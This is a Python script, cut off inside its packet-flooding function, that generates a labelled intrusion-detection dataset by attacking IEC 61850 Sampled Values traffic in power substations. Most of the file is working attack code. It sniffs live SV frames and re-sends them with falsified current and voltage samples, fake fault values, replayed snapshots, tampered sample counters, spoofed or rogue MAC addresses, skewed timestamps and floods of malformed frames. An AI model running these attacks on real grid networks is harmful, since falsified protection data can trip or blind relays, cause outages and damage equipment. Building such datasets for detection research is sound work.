#!/usr/bin/env python3
"""
sv_dataset_generator.py
========================
Single-run, continuous IEC 61850 Sampled Values (SV) attack dataset generator.

Timeline per attack mode:
  [1 s NORMAL warmup] → [attack_0/mode_0 0.5 s] → [0.5 s NORMAL gap] → [attack_1/mode_1 0.5 s] → …

All 31 attack mode windows are executed sequentially without restarting
the process.  Output is a single CSV file compatible with the CsvLogger
schema in sv_attacker.cpp.

Attack schedule (31 runs total):
  data_manipulation  × 14 modes
  replay             ×  1 mode
  sequence_manip     ×  4 modes
  denial_of_service  ×  2 modes
  false_injection    ×  1 mode
  man_in_the_middle  ×  5 modes
  packet_flooding    ×  1 mode
  delay              ×  2 modes
  time_sync_attack   ×  1 mode

Usage:
  sudo python3 sv_dataset_generator.py \
      --iface eth0 \
      --forward-iface eth1 \
      --csv sv_dataset.csv \
      [--normal-sec 1.0] \
      [--attack-sec 0.5] \
      [--gap-sec 0.5] \
      [--smp-rate 4000] \
      [--freq-hz 50.0] \
      [--dry-run]          # simulate without network (for testing)

Dependencies:
  pip install scapy --break-system-packages
"""

import argparse
import csv
import math
import os
import random
import struct
import sys
import threading
import time
import queue
import signal
from collections import deque
from datetime import datetime, timezone
from typing import Optional

# ── optional import: scapy for real packet I/O ──────────────────────────────
try:
    from scapy.all import (
        sendp, sniff, Ether, Dot1Q,
        conf as scapy_conf, get_if_list
    )
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False

# ── Constants ────────────────────────────────────────────────────────────────
SV_ETHERTYPE     = 0x88BA
VLAN_ETHERTYPE   = 0x8100
TARGET_APPID     = 0x4001
SV_WRAP          = 4000          # smpCnt wraps at 4000
CSV_BATCH_SIZE   = 2000
BPF_FILTER = (
    "(ether[12:2] = 0x88ba and ether[14:2] = 0x4001) or "
    "(ether[12:2] = 0x8100 and ether[16:2] = 0x88ba and ether[18:2] = 0x4001)"
)

CHANNEL_NAMES = ["Ia_A", "Ib_A", "Ic_A", "In_A", "Va_V", "Vb_V", "Vc_V", "Vn_V"]

CSV_HEADER = [
    "source", "destination", "type", "appId", "length",
    "svID", "datSet", "smpCnt", "confRev", "refrTm", "refrTmQuality",
    "smpSynch", "smpRate",
    "Ia_A", "Ib_A", "Ic_A", "In_A", "Va_V", "Vb_V", "Vc_V", "Vn_V",
    "forwardTime", "attack"
]

# ── Attack schedule: ordered list of (scenario_label, mutation_mode) ─────────
ATTACK_SCHEDULE = (
    # data_manipulation × 14
    [("data_manipulation", m) for m in [
        "scale", "offset", "zero", "negate", "noise", "force_max",
        "fault_simulation", "step", "ramp", "fake_sine",
        "phase_shift", "harmonic_injection", "phase_swap_ab", "phase_swap_ac"
    ]] +
    # replay × 1
    [("replay", "cycle")] +
    # sequence_manipulation × 4
    [("sequence_manipulation", m) for m in ["rollback", "jump", "zero", "random"]] +
    # denial_of_service × 2
    [("denial_of_service", m) for m in ["malformed_flood", "valid_sv_flood"]] +
    # false_injection × 1
    [("false_injection", "")] +
    # man_in_the_middle × 5
    [("man_in_the_middle", m) for m in ["scale", "offset", "negate", "noise", "phase_shift"]] +
    # packet_flooding × 1
    [("packet_flooding", "")] +
    # delay × 2
    [("delay", m) for m in ["fixed", "random"]] +
    # time_sync_attack × 1
    [("time_sync_attack", "")]
)

# ── Helpers: BER / TLV ───────────────────────────────────────────────────────
def ber_length(length: int) -> bytes:
    if length <= 0x7F:
        return bytes([length])
    elif length <= 0xFF:
        return bytes([0x81, length])
    else:
        return bytes([0x82, (length >> 8) & 0xFF, length & 0xFF])

def tlv(tag: int, value: bytes) -> bytes:
    return bytes([tag]) + ber_length(len(value)) + value

def read_ber_length(data: bytes, offset: int):
    """Returns (length, new_offset) or raises ValueError."""
    if offset >= len(data):
        raise ValueError("truncated")
    first = data[offset]; offset += 1
    if first < 0x80:
        return first, offset
    count = first & 0x7F
    if count == 0 or offset + count > len(data):
        raise ValueError("bad length encoding")
    length = 0
    for _ in range(count):
        length = (length << 8) | data[offset]; offset += 1
    return length, offset

def iter_tlv(data: bytes, start: int, end: int):
    """Yield (tag, value_bytes, value_offset) for each TLV in [start, end)."""
    offset = start
    while offset < end:
        if offset >= len(data):
            break
        tag = data[offset]; offset += 1
        try:
            length, offset = read_ber_length(data, offset)
        except ValueError:
            break
        if offset + length > len(data):
            break
        yield tag, data[offset:offset + length], offset
        offset += length

# ── Helpers: IEEE 754 big-endian float ──────────────────────────────────────
def pack_float_be(v: float) -> bytes:
    return struct.pack(">f", v)

def unpack_float_be(b: bytes) -> float:
    return struct.unpack(">f", b)[0]

# ── Timestamp ────────────────────────────────────────────────────────────────
def make_refr_tm() -> bytes:
    """Build an 8-byte IEC 61850 UTC-timestamp (4s + 3×24-bit frac + 1 TQ)."""
    t = time.time()
    secs = int(t)
    frac_us = int((t - secs) * 1_000_000)
    frac24 = (frac_us * 16_777_216) // 1_000_000
    return struct.pack(">I", secs) + bytes([
        (frac24 >> 16) & 0xFF,
        (frac24 >>  8) & 0xFF,
        frac24         & 0xFF,
        0x0A   # time quality: Class T, within 10 ms
    ])

def ts_float_to_str(ts: float) -> str:
    return f"{ts:.9f}"

# ── SV PDU builder ───────────────────────────────────────────────────────────
def build_sv_pdu(sv_id: str, dat_set: str, smp_cnt: int,
                 samples: list, smp_rate: int = 4000,
                 conf_rev: int = 1, smp_synch: int = 2,
                 qualities: Optional[list] = None) -> bytes:
    """Return a raw SV APDU (tag 0x60 ...) with 8 float+quality slots."""
    s = list(samples); s.extend([0.0] * (8 - len(s)))
    q = list(qualities) if qualities else [0] * 8; q.extend([0] * (8 - len(q)))

    seq_data = b"".join(pack_float_be(s[i]) + struct.pack(">I", q[i]) for i in range(8))

    asdu = (
        tlv(0x80, sv_id.encode())                     # svID
        + (tlv(0x81, dat_set.encode()) if dat_set else b"")  # datSet (optional)
        + tlv(0x82, struct.pack(">H", smp_cnt & 0xFFFF))     # smpCnt
        + tlv(0x83, struct.pack(">I", conf_rev))             # confRev
        + tlv(0x84, make_refr_tm())                          # refrTm
        + tlv(0x85, bytes([smp_synch & 0xFF]))               # smpSynch
        + tlv(0x86, struct.pack(">H", smp_rate & 0xFFFF))    # smpRate
        + tlv(0x87, seq_data)                                # seqData
    )
    wrapped = tlv(0x30, asdu)
    seq_asdu = tlv(0xA2, wrapped)
    inner = tlv(0x80, bytes([1])) + seq_asdu
    return tlv(0x60, inner)

def build_l2_frame(src_mac: str, dst_mac: str, app_id: int,
                   smp_cnt: int, samples: list, smp_rate: int = 4000,
                   sv_id: str = "SV004001", dat_set: str = "LD1/LLN0.SVDataSet",
                   conf_rev: int = 1, smp_synch: int = 2,
                   qualities: Optional[list] = None,
                   vlan_tag: Optional[int] = None) -> bytes:
    apdu = build_sv_pdu(sv_id, dat_set, smp_cnt, samples, smp_rate,
                        conf_rev, smp_synch, qualities)
    src  = bytes(int(x, 16) for x in src_mac.split(":"))
    dst  = bytes(int(x, 16) for x in dst_mac.split(":"))
    hdr  = dst + src
    if vlan_tag is not None:
        hdr += struct.pack(">HH", VLAN_ETHERTYPE, vlan_tag)
    hdr += struct.pack(">HHHhH", SV_ETHERTYPE, app_id,
                       8 + len(apdu), 0, 0)
    frame = hdr + apdu
    if len(frame) < 60:
        frame += b"\x00" * (60 - len(frame))
    return frame

# ── SV frame parser ──────────────────────────────────────────────────────────
class ParsedSV:
    __slots__ = [
        "raw", "src_mac", "dst_mac", "app_id", "pdu_len",
        "has_vlan", "vlan_tag", "header_off",
        "sv_id", "dat_set", "smp_cnt", "conf_rev",
        "smp_synch", "smp_rate", "refr_tm", "refr_tm_quality",
        "samples", "qualities",
        "smp_cnt_off", "smp_cnt_len",
        "smp_synch_off", "smp_synch_len",
        "seq_data_off", "seq_data_len",
        "refr_tm_off",
    ]

    def __init__(self):
        for s in self.__slots__:
            setattr(self, s, None)
        self.has_vlan = False
        self.samples = []
        self.qualities = []
        self.refr_tm_quality = 0

def mac_str(b: bytes) -> str:
    return ":".join(f"{x:02x}" for x in b)

def random_mac() -> str:
    return ":".join([f"{0x02:02x}"] + [f"{random.randint(0, 255):02x}" for _ in range(5)])

def parse_sv_frame(data: bytes) -> Optional[ParsedSV]:
    if len(data) < 22:
        return None
    sv = ParsedSV()
    sv.raw     = data
    sv.dst_mac = mac_str(data[0:6])
    sv.src_mac = mac_str(data[6:12])
    ethertype  = struct.unpack_from(">H", data, 12)[0]
    off = 14
    sv.has_vlan = False
    if ethertype == VLAN_ETHERTYPE and len(data) >= 18:
        sv.has_vlan = True
        sv.vlan_tag = struct.unpack_from(">H", data, 14)[0]
        ethertype   = struct.unpack_from(">H", data, 16)[0]
        off = 18
    if ethertype != SV_ETHERTYPE or len(data) < off + 8:
        return None
    sv.header_off = off
    sv.app_id  = struct.unpack_from(">H", data, off)[0]
    sv.pdu_len = struct.unpack_from(">H", data, off + 2)[0]
    apdu_off   = off + 8
    apdu_len   = max(0, sv.pdu_len - 8)
    apdu_end   = min(len(data), apdu_off + apdu_len)

    # Parse APDU (tag 0x60)
    if apdu_off >= len(data) or data[apdu_off] != 0x60:
        return None
    try:
        outer_len, cursor = read_ber_length(data, apdu_off + 1)
    except ValueError:
        return None
    inner_end = min(apdu_end, cursor + outer_len)

    for tag, val, val_off in iter_tlv(data, cursor, inner_end):
        if tag == 0x80:   # noASDU
            pass
        elif tag == 0xA2:  # seqOfASDU
            for seq_tag, seq_val, seq_val_off in iter_tlv(data, val_off, val_off + len(val)):
                if seq_tag != 0x30:
                    continue
                for a_tag, a_val, a_off in iter_tlv(data, seq_val_off, seq_val_off + len(seq_val)):
                    if a_tag == 0x80:
                        sv.sv_id = a_val.decode(errors="replace")
                    elif a_tag == 0x81:
                        sv.dat_set = a_val.decode(errors="replace")
                    elif a_tag == 0x82:
                        sv.smp_cnt = int.from_bytes(a_val, "big")
                        sv.smp_cnt_off = a_off
                        sv.smp_cnt_len = len(a_val)
                    elif a_tag == 0x83:
                        sv.conf_rev = int.from_bytes(a_val, "big")
                    elif a_tag == 0x84:
                        if len(a_val) == 8:
                            secs  = struct.unpack_from(">I", a_val, 0)[0]
                            frac3 = int.from_bytes(a_val[4:7], "big")
                            sv.refr_tm = secs + frac3 / 16_777_216.0
                            sv.refr_tm_quality = a_val[7]
                            sv.refr_tm_off = a_off
                    elif a_tag == 0x85:
                        sv.smp_synch = int.from_bytes(a_val, "big")
                        sv.smp_synch_off = a_off
                        sv.smp_synch_len = len(a_val)
                    elif a_tag == 0x86:
                        sv.smp_rate = int.from_bytes(a_val, "big")
                    elif a_tag == 0x87:
                        sv.seq_data_off = a_off
                        sv.seq_data_len = len(a_val)
                        for i in range(min(8, len(a_val) // 8)):
                            base = i * 8
                            sv.samples.append(unpack_float_be(a_val[base:base + 4]))
                            sv.qualities.append(struct.unpack_from(">I", a_val, base + 4)[0])
    return sv

# ── In-place patchers ─────────────────────────────────────────────────────────
def patch_smp_cnt(frame_ba: bytearray, sv: ParsedSV, value: int) -> bool:
    off, ln = sv.smp_cnt_off, sv.smp_cnt_len
    if not off or ln < 1 or off + ln > len(frame_ba):
        return False
    for i in range(ln):
        frame_ba[off + i] = (value >> (8 * (ln - 1 - i))) & 0xFF
    return True

def patch_smp_synch(frame_ba: bytearray, sv: ParsedSV, value: int) -> bool:
    off, ln = sv.smp_synch_off, sv.smp_synch_len
    if not off or ln < 1 or off + ln > len(frame_ba):
        return False
    frame_ba[off] = value & 0xFF
    return True

def patch_samples_inplace(frame_ba: bytearray, sv: ParsedSV, samples: list) -> bool:
    off, ln = sv.seq_data_off, sv.seq_data_len
    if not off or ln < 8 or off + ln > len(frame_ba):
        return False
    count = min(8, len(samples), ln // 8)
    for i in range(count):
        b = pack_float_be(samples[i])
        frame_ba[off + i * 8:off + i * 8 + 4] = b
    return True

def patch_refr_tm(frame_ba: bytearray, sv: ParsedSV,
                  skew_ms: int = 0, corrupt_tq: bool = False) -> bool:
    """Patch timestamp in-place; scan frame for tag 0x84 len 0x08."""
    start = (sv.header_off or 14) + 8
    pos = start
    while pos + 10 <= len(frame_ba):
        if frame_ba[pos] == 0x84 and frame_ba[pos + 1] == 0x08:
            ts = pos + 2
            secs = struct.unpack_from(">I", frame_ba, ts)[0]
            skew_s   = skew_ms // 1000
            skew_rem = skew_ms  % 1000
            secs = (secs + skew_s) & 0xFFFFFFFF
            struct.pack_into(">I", frame_ba, ts, secs)
            frac24 = int.from_bytes(frame_ba[ts + 4:ts + 7], "big")
            frac_delta = (skew_rem * 16_777_216) // 1000
            frac24 = (frac24 + frac_delta) & 0xFFFFFF
            frame_ba[ts + 4] = (frac24 >> 16) & 0xFF
            frame_ba[ts + 5] = (frac24 >>  8) & 0xFF
            frame_ba[ts + 6] =  frac24        & 0xFF
            if corrupt_tq:
                frame_ba[ts + 7] |= 0xC0
            return True
        pos += 1
    return False

# ── Sample mutation ───────────────────────────────────────────────────────────
_ramp_value = 0.0

def reset_ramp():
    global _ramp_value
    _ramp_value = 0.0

def mutate_samples(samples: list, mode: str,
                   scale: float = 1.2,
                   current_offset: float = 50.0,
                   voltage_offset: float = 500.0,
                   freq_hz: float = 50.0,
                   smp_cnt: int = 0,
                   smp_rate: int = 4000,
                   phase_shift_rad: float = 0.0,
                   harmonic_amp_frac: float = 0.3) -> list:
    global _ramp_value
    out = list(samples); out.extend([0.0] * (8 - len(out)))
    N = 8

    if mode == "scale":
        out = [v * scale for v in out]
    elif mode == "offset":
        out = [
            (v + (current_offset if i < 4 else voltage_offset))
            if i not in (3, 7) else v
            for i, v in enumerate(out)
        ]
    elif mode == "zero":
        out = [0.0] * N
    elif mode == "negate":
        out = [-v for v in out]
    elif mode == "noise":
        out = [v + random.uniform(-100.0, 100.0) for v in out]
    elif mode == "force_max":
        out = [99999.0] * N
    elif mode == "fault_simulation":
        out = [v * 10.0 if i < 4 else v for i, v in enumerate(out)]
    elif mode == "step":
        step_val = scale * 1000.0
        out = [step_val] * N
    elif mode == "ramp":
        _ramp_value += current_offset * 0.01
        out = [v + _ramp_value for v in out]
    elif mode == "fake_sine":
        angle = 2.0 * math.pi * freq_hz * smp_cnt / smp_rate
        i_peak, v_peak = 141.4, 155563.0
        ph = [0.0, -2.0943951, 2.0943951, 0.0]
        out = [i_peak * math.sin(angle + ph[i]) for i in range(4)] + \
              [v_peak * math.sin(angle + ph[i]) for i in range(4)]
    elif mode == "phase_shift":
        angle = 2.0 * math.pi * freq_hz * smp_cnt / smp_rate
        ph = [0.0, 2.0943951, 4.1887902, 0.0]
        out[:4] = [abs(out[i]) * math.sin(angle - ph[i] + phase_shift_rad) for i in range(4)]
        out[4:] = [abs(out[i]) * math.sin(angle - ph[i - 4] + phase_shift_rad) for i in range(4, 8)]
    elif mode == "harmonic_injection":
        angle = 2.0 * math.pi * freq_hz * smp_cnt / smp_rate
        out = [v + harmonic_amp_frac * abs(v) * math.sin(3.0 * angle) for v in out]
    elif mode == "phase_swap_ab":
        out[0], out[1] = out[1], out[0]
        out[4], out[5] = out[5], out[4]
    elif mode == "phase_swap_ac":
        out[0], out[2] = out[2], out[0]
        out[4], out[6] = out[6], out[4]
    return out

# ── CSV logger (background writer thread) ─────────────────────────────────────
class CsvLogger:
    def __init__(self, path: str):
        self._path = path
        self._q: queue.Queue = queue.Queue(maxsize=500_000)
        self._stop = threading.Event()
        self._logged = 0
        self._dropped = 0
        self._thread = threading.Thread(target=self._writer, daemon=True)
        # Truncate / create the file and write header
        with open(path, "w", newline="") as f:
            csv.writer(f).writerow(CSV_HEADER)
        self._thread.start()

    def _writer(self):
        batch = []
        with open(self._path, "a", newline="") as f:
            w = csv.writer(f)
            while not self._stop.is_set() or not self._q.empty():
                try:
                    row = self._q.get(timeout=0.05)
                    batch.append(row)
                    if len(batch) >= CSV_BATCH_SIZE:
                        w.writerows(batch)
                        f.flush()
                        self._logged += len(batch)
                        batch.clear()
                except queue.Empty:
                    if batch:
                        w.writerows(batch)
                        f.flush()
                        self._logged += len(batch)
                        batch.clear()
            if batch:
                w.writerows(batch)
                f.flush()
                self._logged += len(batch)

    def log(self, row: dict):
        try:
            self._q.put_nowait([row.get(k, "N/A") for k in CSV_HEADER])
        except queue.Full:
            self._dropped += 1

    def stop(self):
        self._stop.set()
        self._thread.join(timeout=10)

    @property
    def logged(self): return self._logged
    @property
    def dropped(self): return self._dropped

# ── Row builder ────────────────────────────────────────────────────────────────
def build_row(sv: Optional[ParsedSV], attack_label: str,
              samples: Optional[list] = None,
              src_mac: Optional[str] = None,
              dst_mac: Optional[str] = None,
              cfg=None) -> dict:
    """Build a CSV row dict from a parsed frame (or defaults when sv is None)."""
    if sv is None:
        # Synthetic row (generated frames, e.g. DoS, false injection)
        s = samples or [0.0] * 8
        row = {
            "source":      src_mac or (cfg.src_mac if cfg else "N/A"),
            "destination": dst_mac or (cfg.dst_mac if cfg else "N/A"),
            "type":        "0x88ba",
            "appId":       str(TARGET_APPID),
            "length":      "N/A",
            "svID":        cfg.sv_id if cfg else "SV004001",
            "datSet":      cfg.dat_set if cfg else "LD1/LLN0.SVDataSet",
            "smpCnt":      "N/A",
            "confRev":     "1",
            "refrTm":      ts_float_to_str(time.time()),
            "refrTmQuality": "0",
            "smpSynch":    "2",
            "smpRate":     str(cfg.smp_rate if cfg else 4000),
            "attack":      attack_label,
            "forwardTime": ts_float_to_str(time.time()),
        }
        for i, name in enumerate(CHANNEL_NAMES):
            row[name] = f"{s[i]:.3f}" if i < len(s) else "0.000"
        return row

    s = samples if samples is not None else sv.samples
    s = list(s); s.extend([0.0] * (8 - len(s)))
    row = {
        "source":        sv.src_mac or "N/A",
        "destination":   sv.dst_mac or "N/A",
        "type":          "0x88ba",
        "appId":         str(sv.app_id) if sv.app_id is not None else "N/A",
        "length":        str(sv.pdu_len) if sv.pdu_len is not None else "N/A",
        "svID":          sv.sv_id or "N/A",
        "datSet":        sv.dat_set or "N/A",
        "smpCnt":        str(sv.smp_cnt) if sv.smp_cnt is not None else "N/A",
        "confRev":       str(sv.conf_rev) if sv.conf_rev is not None else "N/A",
        "refrTm":        ts_float_to_str(sv.refr_tm) if sv.refr_tm else "N/A",
        "refrTmQuality": str(sv.refr_tm_quality),
        "smpSynch":      str(sv.smp_synch) if sv.smp_synch is not None else "N/A",
        "smpRate":       str(sv.smp_rate)  if sv.smp_rate  is not None else "N/A",
        "attack":        attack_label,
        "forwardTime":   ts_float_to_str(time.time()),
    }
    for i, name in enumerate(CHANNEL_NAMES):
        row[name] = f"{s[i]:.3f}"
    return row

# ── Packet sender / receiver (real or dry-run) ────────────────────────────────
class PacketIO:
    """Thin wrapper: real Scapy send/sniff or dry-run simulation."""
    def __init__(self, cfg):
        self.cfg = cfg
        self._live_frames: deque = deque(maxlen=8000)   # simulated SV ring
        self._sniff_thread: Optional[threading.Thread] = None
        self._running = False
        self._lock = threading.Lock()
        self._synthetic_cnt = 0

        if not cfg.dry_run and not SCAPY_AVAILABLE:
            print("[error] scapy not installed; use --dry-run or: pip install scapy",
                  file=sys.stderr)
            sys.exit(1)

    def start(self):
        self._running = True
        if self.cfg.dry_run:
            self._sniff_thread = threading.Thread(
                target=self._simulate_sv_stream, daemon=True)
        else:
            scapy_conf.iface = self.cfg.iface
            self._sniff_thread = threading.Thread(
                target=self._real_sniff, daemon=True)
        self._sniff_thread.start()

    def _simulate_sv_stream(self):
        """Inject synthetic 50 Hz SV frames into the ring buffer at ~4000 pps."""
        smp_cnt = 0
        freq = self.cfg.freq_hz
        rate = self.cfg.smp_rate
        i_peak, v_peak = 141.4, 155563.0
        phase = [0.0, -2.0943951, 2.0943951, 0.0]
        while self._running:
            angle = 2.0 * math.pi * freq * smp_cnt / rate
            samples = (
                [i_peak * math.sin(angle + phase[i]) for i in range(4)] +
                [v_peak * math.sin(angle + phase[i]) for i in range(4)]
            )
            raw = build_l2_frame(
                self.cfg.src_mac, self.cfg.dst_mac, TARGET_APPID,
                smp_cnt, samples, rate, self.cfg.sv_id, self.cfg.dat_set
            )
            with self._lock:
                self._live_frames.append(raw)
            smp_cnt = (smp_cnt + 1) % SV_WRAP
            time.sleep(1.0 / rate)

    def _real_sniff(self):
        """Sniff SV frames on the capture interface into the ring buffer."""
        def handle(pkt):
            if not self._running:
                return
            raw = bytes(pkt)
            with self._lock:
                self._live_frames.append(raw)
        try:
            sniff(iface=self.cfg.iface, filter=BPF_FILTER,
                  prn=handle, store=False,
                  stop_filter=lambda _: not self._running)
        except Exception as e:
            print(f"[sniff error] {e}", file=sys.stderr)

    def next_frame(self) -> Optional[bytes]:
        """Pop the oldest captured frame (non-blocking)."""
        with self._lock:
            return self._live_frames.popleft() if self._live_frames else None

    def send(self, frame: bytes):
        if self.cfg.dry_run:
            return   # discard
        try:
            sendp(Ether(frame), iface=self.cfg.forward_iface, verbose=False)
        except Exception as e:
            pass   # suppress per-packet errors; logged at caller

    def stop(self):
        self._running = False
        if self._sniff_thread:
            self._sniff_thread.join(timeout=2.0)

# ── Attack implementations ─────────────────────────────────────────────────────
def _default_samples(cfg) -> list:
    return [100.0, 100.0, 100.0, 0.0, 110000.0, 110000.0, 110000.0, 0.0]

def run_normal(io: PacketIO, logger: CsvLogger, cfg,
               duration_sec: float):
    """Forward captured frames as 'normal' label for `duration_sec` seconds."""
    deadline = time.monotonic() + duration_sec
    while time.monotonic() < deadline:
        raw = io.next_frame()
        if raw is None:
            time.sleep(0.0001)
            continue
        sv = parse_sv_frame(raw)
        if sv is None or (sv.app_id is not None and sv.app_id != TARGET_APPID):
            continue
        io.send(raw)
        row = build_row(sv, "normal", cfg=cfg)
        logger.log(row)

def run_data_manipulation(io: PacketIO, logger: CsvLogger, cfg,
                          mode: str, duration_sec: float):
    """DATA_MANIPULATION: mutate channel samples in-place."""
    reset_ramp()
    phase_shift_rad = cfg.phase_shift_deg * math.pi / 180.0
    deadline = time.monotonic() + duration_sec
    affected = random.sample(range(8), random.randint(4, 8))
    while time.monotonic() < deadline:
        raw = io.next_frame()
        if raw is None:
            time.sleep(0.0001); continue
        sv = parse_sv_frame(raw)
        if sv is None or sv.app_id != TARGET_APPID:
            continue
        base = sv.samples if sv.samples else _default_samples(cfg)
        rate = sv.smp_rate or cfg.smp_rate
        mutated_all = mutate_samples(
            base, mode,
            scale=random.uniform(1.5, 3.0),
            current_offset=random.uniform(50.0, 100.0),
            voltage_offset=random.uniform(-1000.0, 1000.0),
            freq_hz=cfg.freq_hz,
            smp_cnt=sv.smp_cnt or 0,
            smp_rate=rate,
            phase_shift_rad=phase_shift_rad,
            harmonic_amp_frac=cfg.harmonic_frac,
        )
        # Apply only to the selected channel subset
        mutated = list(base); mutated.extend([0.0] * (8 - len(mutated)))
        for idx in affected:
            mutated[idx] = mutated_all[idx]

        frame_ba = bytearray(raw)
        if not patch_samples_inplace(frame_ba, sv, mutated):
            frame_ba = bytearray(build_l2_frame(
                sv.src_mac, sv.dst_mac, sv.app_id,
                sv.smp_cnt or 0, mutated, rate,
                sv.sv_id or cfg.sv_id, sv.dat_set or cfg.dat_set,
                sv.conf_rev or 1, sv.smp_synch or 2, sv.qualities,
            ))
        io.send(bytes(frame_ba))
        logger.log(build_row(sv, f"data_manipulation/{mode}", mutated, cfg=cfg))

def run_replay(io: PacketIO, logger: CsvLogger, cfg,
               mode: str, duration_sec: float):
    """REPLAY: build buffer during first half, replay frozen snapshot."""
    replay_buf: deque = deque(maxlen=500)
    snapshot: list = []
    cursor = 0
    snapshot_taken = False
    deadline = time.monotonic() + duration_sec

    while time.monotonic() < deadline:
        raw = io.next_frame()
        if raw is None:
            time.sleep(0.0001); continue
        sv = parse_sv_frame(raw)
        if sv is None or sv.app_id != TARGET_APPID:
            continue

        if not snapshot_taken:
            replay_buf.append(raw)
            if len(replay_buf) >= 200:
                snapshot = list(replay_buf)
                snapshot_taken = True
            io.send(raw)
            logger.log(build_row(sv, "normal", cfg=cfg))
        else:
            replay_frame = snapshot[cursor] if mode != "random" \
                else random.choice(snapshot)
            cursor = (cursor + 1) % len(snapshot)
            io.send(replay_frame)
            rsv = parse_sv_frame(replay_frame)
            s = rsv.samples if rsv and rsv.samples else [0.0] * 8
            logger.log(build_row(rsv or sv, f"replay/{mode}", s, cfg=cfg))

def run_sequence_manipulation(io: PacketIO, logger: CsvLogger, cfg,
                               mode: str, duration_sec: float):
    """SEQUENCE_MANIPULATION: tamper smpCnt field."""
    rollback_off = random.randint(25, 100)
    deadline = time.monotonic() + duration_sec
    while time.monotonic() < deadline:
        raw = io.next_frame()
        if raw is None:
            time.sleep(0.0001); continue
        sv = parse_sv_frame(raw)
        if sv is None or sv.app_id != TARGET_APPID:
            continue
        cur = max(0, sv.smp_cnt or 0)
        if mode == "rollback":
            nxt = (cur - rollback_off + SV_WRAP) % SV_WRAP
        elif mode == "jump":
            nxt = (cur + random.randint(50, 500)) % SV_WRAP
        elif mode == "zero":
            nxt = 0
        else:  # random
            nxt = random.randint(0, SV_WRAP - 1)
        frame_ba = bytearray(raw)
        if not patch_smp_cnt(frame_ba, sv, nxt):
            frame_ba = bytearray(build_l2_frame(
                sv.src_mac, sv.dst_mac, sv.app_id,
                nxt, sv.samples or _default_samples(cfg),
                sv.smp_rate or cfg.smp_rate,
                sv.sv_id or cfg.sv_id, sv.dat_set or cfg.dat_set,
            ))
        io.send(bytes(frame_ba))
        logger.log(build_row(sv, f"sequence_manipulation/{mode}", cfg=cfg))

def run_denial_of_service(io: PacketIO, logger: CsvLogger, cfg,
                           mode: str, duration_sec: float):
    """DENIAL_OF_SERVICE: burst malformed or valid SV frames."""
    smp_cnt = 0
    deadline = time.monotonic() + duration_sec
    while time.monotonic() < deadline:
        # Wait for at least one captured frame tick to pace the loop
        raw = io.next_frame()
        if raw is None:
            time.sleep(0.0001); continue
        sv = parse_sv_frame(raw)
        if sv is None or (sv.app_id is not None and sv.app_id != TARGET_APPID):
            continue

        burst = random.randint(3, 20)
        for _ in range(burst):
            vals = [0.0] * 8
            if mode == "malformed_flood":
                # Random bytes with SV EtherType header
                apdu_junk = bytes([random.randint(0, 255)
                                   for _ in range(random.randint(8, 96))])
                src = bytes(int(x, 16) for x in cfg.src_mac.split(":"))
                dst = bytes(int(x, 16) for x in cfg.dst_mac.split(":"))
                frame = (dst + src
                         + struct.pack(">HH", VLAN_ETHERTYPE, 4 << 13)
                         + struct.pack(">HHHH", SV_ETHERTYPE, TARGET_APPID,
                                       8 + len(apdu_junk), 0)
                         + apdu_junk)
                frame += b"\x00" * max(0, 60 - len(frame))
            else:  # valid_sv_flood
                value = random.choice([100.0, 141.4, 99999.0])
                vals = [value] * 8
                frame = build_l2_frame(
                    cfg.src_mac, cfg.dst_mac, TARGET_APPID,
                    smp_cnt, vals, cfg.smp_rate,
                    cfg.sv_id, cfg.dat_set,
                )
                smp_cnt = (smp_cnt + 1) % SV_WRAP
            io.send(frame)
            row = build_row(None, f"denial_of_service/{mode}", vals,
                            src_mac=cfg.src_mac, dst_mac=cfg.dst_mac, cfg=cfg)
            logger.log(row)
        time.sleep(0.00005)   # ~20 kHz tick ceiling

def run_false_injection(io: PacketIO, logger: CsvLogger, cfg,
                        duration_sec: float):
    """FALSE_INJECTION: replace stream with rogue synthesised sine wave."""
    deadline = time.monotonic() + duration_sec
    while time.monotonic() < deadline:
        raw = io.next_frame()
        if raw is None:
            time.sleep(0.0001); continue
        sv = parse_sv_frame(raw)
        if sv is None or sv.app_id != TARGET_APPID:
            continue
        rate = sv.smp_rate or cfg.smp_rate
        smp_cnt = sv.smp_cnt or 0
        angle = 2.0 * math.pi * (smp_cnt % rate) / rate
        i_pk, v_pk = 141.4, 155563.0
        ph = [0.0, -2.0943951, 2.0943951, 0.0]
        samples = (
            [i_pk * math.sin(angle + ph[i]) for i in range(4)] +
            [v_pk * math.sin(angle + ph[i]) for i in range(4)]
        )
        # Use a rogue src MAC, smpSynch = 1 (GPS-synchronised)
        rogue_mac = random_mac()
        frame = build_l2_frame(
            rogue_mac, sv.dst_mac, sv.app_id,
            smp_cnt, samples, rate,
            sv.sv_id or cfg.sv_id, sv.dat_set or cfg.dat_set,
            sv.conf_rev or 1, smp_synch=1,
        )
        io.send(frame)
        logger.log(build_row(sv, "false_injection", samples, src_mac=rogue_mac, cfg=cfg))

def run_man_in_the_middle(io: PacketIO, logger: CsvLogger, cfg,
                           mode: str, duration_sec: float):
    """MAN_IN_THE_MIDDLE: mutate and re-inject with spoofed src MAC."""
    spoof_mac = random_mac()
    phase_shift_rad = cfg.phase_shift_deg * math.pi / 180.0
    deadline = time.monotonic() + duration_sec
    while time.monotonic() < deadline:
        raw = io.next_frame()
        if raw is None:
            time.sleep(0.0001); continue
        sv = parse_sv_frame(raw)
        if sv is None or sv.app_id != TARGET_APPID:
            continue
        base = sv.samples if sv.samples else _default_samples(cfg)
        samples = mutate_samples(
            base, mode,
            scale=random.uniform(0.7, 1.3),
            current_offset=random.uniform(-50.0, 50.0),
            voltage_offset=random.uniform(-1000.0, 1000.0),
            freq_hz=cfg.freq_hz,
            smp_cnt=sv.smp_cnt or 0,
            smp_rate=sv.smp_rate or cfg.smp_rate,
            phase_shift_rad=phase_shift_rad,
        )
        frame_ba = bytearray(raw)
        # Spoof source MAC bytes 6-11
        sm = bytes(int(x, 16) for x in spoof_mac.split(":"))
        frame_ba[6:12] = sm
        if not patch_samples_inplace(frame_ba, sv, samples):
            frame_ba = bytearray(build_l2_frame(
                spoof_mac, sv.dst_mac, sv.app_id,
                sv.smp_cnt or 0, samples,
                sv.smp_rate or cfg.smp_rate,
                sv.sv_id or cfg.sv_id, sv.dat_set or cfg.dat_set,
            ))
        io.send(bytes(frame_ba))
        logger.log(build_row(sv, f"man_in_the_middle/{mode}", samples, src_mac=spoof_mac, cfg=cfg))

def run_packet_flooding(io: PacketIO, logger: CsvLogger, cfg,
                         duration_sec: float):
